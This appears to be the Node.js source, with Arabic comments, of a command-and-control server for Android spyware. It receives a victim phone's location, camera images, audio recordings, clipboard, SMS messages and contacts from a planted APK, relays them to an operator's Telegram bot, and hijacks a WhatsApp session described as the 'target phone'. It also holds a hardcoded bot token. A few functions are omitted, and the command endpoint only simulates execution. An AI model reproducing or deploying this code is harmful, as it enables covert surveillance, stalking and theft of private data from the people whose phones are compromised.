const { default: makeWASocket, useMultiFileAuthState } = require('@whiskeysockets/baileys');
const TelegramBot = require('node-telegram-bot-api');
const express = require('express');
const axios = require('axios');
const app = express();
const port = process.env.PORT || 3000;

// 🔐 إعداد التلجرام
const telegramToken = '8323283006:AAES3GC8Y2vA5NsPYSb8p2nKoHAjZ0n1ZeM';
const bot = new TelegramBot(telegramToken, { polling: true });

let whatsappClient = null;
let connectedDevices = new Map(); // تخزين الأجهزة المتصلة

// 🆔 آيدي التلجرام
const adminIds = ['7604667042'];

// تفعيل JSON للطلبات
app.use(express.json());

// أوامر التلجرام الرئيسية
const commands = {
    start: `
🤖 **نظام التحكم الكامل بالهاتف - George96399**

📱 **الأجهزة المتصلة:** ${connectedDevices.size}

📍 **الميزات المتاحة:**
🔴 Real-time Monitoring
📡 معلومات الشبكة والجهاز
📳 التحكم بالاهتزاز
📍 الموقع الجغرافي الحي
✉️ إدارة الرسائل والجهات
📷 الكاميرا والميكروفون
📋 الحافظة والملفات
🎙️ تسجيل الصوت
📸 لقطات الشاشة

📱 **استخدم الأزرار أدناه للتحكم:**
    `,
    buttons: [
        [{ text: '📡 معلومات الجهاز', callback_data: 'device_info' }],
        [{ text: '📍 الموقع الحي', callback_data: 'location' }],
        [{ text: '📷 الكاميرا', callback_data: 'camera' }],
        [{ text: '✉️ الرسائل', callback_data: 'messages' }],
        [{ text: '🎙️ الصوت', callback_data: 'audio' }],
        [{ text: '⚙️ إعدادات متقدمة', callback_data: 'advanced' }]
    ]
};

// 🔄 راوتر لاستقبال بيانات من APK
app.post('/api/device/connect', (req, res) => {
    const deviceData = req.body;
    const deviceId = deviceData.deviceId || generateDeviceId();
    
    connectedDevices.set(deviceId, {
        ...deviceData,
        lastSeen: new Date(),
        ip: req.ip
    });
    
    console.log(`📱 جهاز متصل: ${deviceId}`);
    notifyAdmins(`📱 جهاز جديد متصل:\n🆔: ${deviceId}\n📱: ${deviceData.deviceModel || 'غير معروف'}`);
    
    res.json({ 
        status: 'success', 
        deviceId: deviceId,
        message: 'تم الاتصال بالسيرفر بنجاح'
    });
});

// 📍 استقبال الموقع من APK
app.post('/api/device/location', (req, res) => {
    const { deviceId, latitude, longitude, accuracy } = req.body;
    
    console.log(`📍 موقع جديد من ${deviceId}: ${latitude}, ${longitude}`);
    notifyAdmins(`📍 موقع الجهاز:\n🆔: ${deviceId}\n🌍: ${latitude}, ${longitude}\n🎯 دقة: ${accuracy}m`);
    
    res.json({ status: 'received' });
});

// 📷 استقبال الصور من APK
app.post('/api/device/camera', (req, res) => {
    const { deviceId, image, cameraType } = req.body;
    
    console.log(`📷 صورة من ${deviceId} - كاميرا: ${cameraType}`);
    // هنا يمكن حفظ الصورة أو إرسالها للتلجرام
    
    res.json({ status: 'received' });
});

// 🎙️ استقبال التسجيلات الصوتية
app.post('/api/device/audio', (req, res) => {
    const { deviceId, audio, duration } = req.body;
    
    console.log(`🎙️ تسجيل صوتي من ${deviceId} - المدة: ${duration}ث`);
    notifyAdmins(`🎙️ تسجيل صوتي جديد:\n🆔: ${deviceId}\n⏱️: ${duration} ثانية`);
    
    res.json({ status: 'received' });
});

// 📋 استقبال الحافظة
app.post('/api/device/clipboard', (req, res) => {
    const { deviceId, clipboardText } = req.body;
    
    console.log(`📋 حافظة من ${deviceId}: ${clipboardText}`);
    notifyAdmins(`📋 محتوى الحافظة:\n🆔: ${deviceId}\n📝: ${clipboardText}`);
    
    res.json({ status: 'received' });
});

// ✉️ استقبال الرسائل
app.post('/api/device/messages', (req, res) => {
    const { deviceId, messages } = req.body;
    
    console.log(`✉️ ${messages.length} رسالة من ${deviceId}`);
    messages.forEach(msg => {
        notifyAdmins(`✉️ رسالة SMS:\n🆔: ${deviceId}\n📞 من: ${msg.address}\n💬: ${msg.body}`);
    });
    
    res.json({ status: 'received' });
});

// 👥 استقبال جهات الاتصال
app.post('/api/device/contacts', (req, res) => {
    const { deviceId, contacts } = req.body;
    
    console.log(`👥 ${contacts.length} جهة اتصال من ${deviceId}`);
    notifyAdmins(`👥 جهات الاتصال:\n🆔: ${deviceId}\n👤 العدد: ${contacts.length}`);
    
    res.json({ status: 'received' });
});

// 📲 إرسال أوامر إلى APK
app.post('/api/device/command', (req, res) => {
    const { deviceId, command, parameters } = req.body;
    
    console.log(`📲 أمر إلى ${deviceId}: ${command}`, parameters);
    
    // محاكاة تنفيذ الأمر
    const response = {
        status: 'executed',
        command: command,
        result: `تم تنفيذ ${command} بنجاح`
    };
    
    res.json(response);
});

// 🔍 الحصول على قائمة الأجهزة المتصلة
app.get('/api/devices', (req, res) => {
    const devices = Array.from(connectedDevices.entries()).map(([id, data]) => ({
        id: id,
        model: data.deviceModel,
        lastSeen: data.lastSeen,
        ip: data.ip
    }));
    
    res.json({ devices: devices });
});

// توليد آيدي فريد للجهاز
function generateDeviceId() {
    return 'DEV_' + Math.random().toString(36).substr(2, 9).toUpperCase();
}

// تهيئة واتساب
async function connectWhatsApp() {
    try {
        const { state, saveCreds } = await useMultiFileAuthState('auth_info');
        
        whatsappClient = makeWASocket({
            auth: state,
            printQRInTerminal: true,
            logger: console
        });

        whatsappClient.ev.on('connection.update', (update) => {
            const { connection, qr } = update;
            
            if (qr) {
                console.log('🔐 QR Code for WhatsApp:');
                require('qrcode-terminal').generate(qr, { small: true });
                notifyAdmins('📱 يرجى مسح كود QR للاتصال بالواتساب');
            }

            if (connection === 'open') {
                console.log('✅ Connected to WhatsApp!');
                notifyAdmins('✅ تم الاتصال بالهاتف المستهدف بنجاح');
            }

            if (connection === 'close') {
                console.log('❌ Disconnected from WhatsApp');
                notifyAdmins('❌ انقطع الاتصال بالهاتف المستهدف');
                setTimeout(connectWhatsApp, 5000);
            }
        });

        whatsappClient.ev.on('creds.update', saveCreds);
        
        // استقبال الرسائل الواردة
        whatsappClient.ev.on('messages.upsert', ({ messages }) => {
            handleIncomingMessages(messages);
        });

    } catch (error) {
        console.error('❌ Error connecting to WhatsApp:', error);
        notifyAdmins('❌ خطأ في الاتصال بالواتساب: ' + error.message);
    }
}

// معالجة الرسائل الواردة
function handleIncomingMessages(messages) {
    messages.forEach(message => {
        if (message.key.fromMe) return;
        
        const sender = message.key.remoteJid;
        const text = message.message?.conversation || message.message?.extendedTextMessage?.text || '';
        
        if (text) {
            console.log(`📩 رسالة جديدة من: ${sender}`);
            console.log(`📝 المحتوى: ${text}`);
            
            notifyAdmins(`📩 رسالة واتساب:\n👤 من: ${sender}\n💬 نص: ${text}`);
        }
    });
}

// إرسال إشعار للمسؤولين
function notifyAdmins(message) {
    adminIds.forEach(chatId => {
        try {
            bot.sendMessage(chatId, message).catch(error => {
                console.error('Error sending notification:', error);
            });
        } catch (error) {
            console.error('Error in notifyAdmins:', error);
        }
    });
}

// أوامر التلجرام
bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    updateMainMenu(chatId);
});

bot.onText(/\/devices/, (msg) => {
    const chatId = msg.chat.id;
    showConnectedDevices(chatId);
});

bot.onText(/\/status/, (msg) => {
    const chatId = msg.chat.id;
    const status = whatsappClient ? '✅ متصل بالواتساب' : '❌ غير متصل';
    const devicesCount = connectedDevices.size;
    
    bot.sendMessage(chatId, 
        `📊 حالة النظام:\n` +
        `🤖 واتساب: ${status}\n` +
        `📱 الأجهزة: ${devicesCount} متصل\n` +
        `🕒 الوقت: ${new Date().toLocaleString()}`
    );
});

// تحديث القائمة الرئيسية
function updateMainMenu(chatId) {
    const updatedCommands = {
        ...commands,
        start: commands.start.replace('${connectedDevices.size}', connectedDevices.size)
    };
    
    bot.sendMessage(chatId, updatedCommands.start, {
        reply_markup: {
            inline_keyboard: updatedCommands.buttons
        },
        parse_mode: 'Markdown'
    });
}

// عرض الأجهزة المتصلة
async function showConnectedDevices(chatId) {
    if (connectedDevices.size === 0) {
        return bot.sendMessage(chatId, '❌ لا توجد أجهزة متصلة حالياً');
    }
    
    let devicesText = `📱 **الأجهزة المتصلة (${connectedDevices.size}):**\n\n`;
    
    connectedDevices.forEach((device, deviceId) => {
        const lastSeen = new Date(device.lastSeen).toLocaleTimeString();
        devicesText += `🆔: ${deviceId}\n`;
        devicesText += `📱: ${device.deviceModel || 'غير معروف'}\n`;
        devicesText += `⏰: ${lastSeen}\n`;
        devicesText += `🌐: ${device.ip}\n`;
        devicesText += `──────────────\n`;
    });
    
    bot.sendMessage(chatId, devicesText, { parse_mode: 'Markdown' });
}

// معالجة أزرار القائمة
bot.on('callback_query', async (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data;
    const chatId = msg.chat.id;

    try {
        switch(data) {
            case 'device_info':
                await sendDeviceInfo(chatId);
                break;
            case 'location':
                await requestLocation(chatId);
                break;
            case 'camera':
                await showCameraMenu(chatId);
                break;
            case 'messages':
                await showMessagesMenu(chatId);
                break;
            case 'audio':
                await showAudioMenu(chatId);
                break;
            case 'advanced':
                await showAdvancedMenu(chatId);
                break;
            case 'back_main':
                await updateMainMenu(chatId);
                break;
        }
        
        bot.answerCallbackQuery(callbackQuery.id, { text: '✅ تم تنفيذ الأمر' });
        
    } catch (error) {
        console.error('Error handling callback:', error);
        bot.answerCallbackQuery(callbackQuery.id, { text: '❌ خطأ في التنفيذ' });
    }
});

// باقي الدوال تبقى كما هي (sendDeviceInfo, requestLocation, etc.)
// ... [نفس الدوال السابقة]

// خادم الويب
app.get('/', (req, res) => {
    res.send(`
        <html>
            <head>
                <title>Phone Control System - George96399</title>
                <meta charset="utf-8">
                <style>
                    body { 
                        font-family: Arial, sans-serif; 
                        background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                        color: white;
                        text-align: center;
                        padding: 50px;
                    }
                    .container {
                        background: rgba(255,255,255,0.1);
                        padding: 30px;
                        border-radius: 15px;
                        backdrop-filter: blur(10px);
                        max-width: 800px;
                        margin: 0 auto;
                    }
                    h1 { font-size: 2.5em; margin-bottom: 20px; }
                    .status { 
                        background: green; 
                        color: white; 
                        padding: 10px; 
                        border-radius: 5px;
                        margin: 10px 0;
                    }
                    .api-info {
                        background: rgba(255,255,255,0.2);
                        padding: 15px;
                        border-radius: 10px;
                        margin: 15px 0;
                        text-align: left;
                    }
                </style>
            </head>
            <body>
                <div class="container">
                    <h1>🤖 نظام التحكم بالهاتف</h1>
                    <div class="status">✅ النظام يعمل بشكل صحيح</div>
                    
                    <div class="api-info">
                        <h3>📱 معلومات APK:</h3>
                        <p><strong>🔗 رابط السيرفر:</strong> ${req.protocol}://${req.get('host')}</p>
                        <p><strong>🛣️ Endpoints:</strong></p>
                        <ul>
                            <li><code>/api/device/connect</code> - اتصال الجهاز</li>
                            <li><code>/api/device/location</code> - إرسال الموقع</li>
                            <li><code>/api/device/camera</code> - إرسال الصور</li>
                            <li><code>/api/device/audio</code> - إرسال التسجيلات</li>
                            <li><code>/api/devices</code> - قائمة الأجهزة</li>
                        </ul>
                    </div>
                    
                    <p><strong>المستخدم:</strong> George96399</p>
                    <p><strong>آيدي التلجرام:</strong> 7604667042</p>
                    <p><strong>الأجهزة المتصلة:</strong> <span id="deviceCount">${connectedDevices.size}</span></p>
                    
                    <p>🚀 استخدم بوت التلجرام للتحكم الكامل بالهاتف</p>
                </div>

                <script>
                    // تحديث عدد الأجهزة تلقائياً
                    function updateDeviceCount() {
                        fetch('/api/devices')
                            .then(response => response.json())
                            .then(data => {
                                document.getElementById('deviceCount').textContent = data.devices.length;
                            });
                    }
                    
                    setInterval(updateDeviceCount, 5000);
                </script>
            </body>
        </html>
    `);
});

// بدء التشغيل
app.listen(port, () => {
    console.log('🚀 =================================');
    console.log('🤖 نظام التحكم بالهاتف - George96399');
    console.log('📞 آيدي التلجرام: 7604667042');
    console.log('🔗 السيرفر شغال على PORT:', port);
    console.log('📱 جاهز لاستقبال اتصالات APK');
    console.log('🚀 =================================');
    
    connectWhatsApp();
});
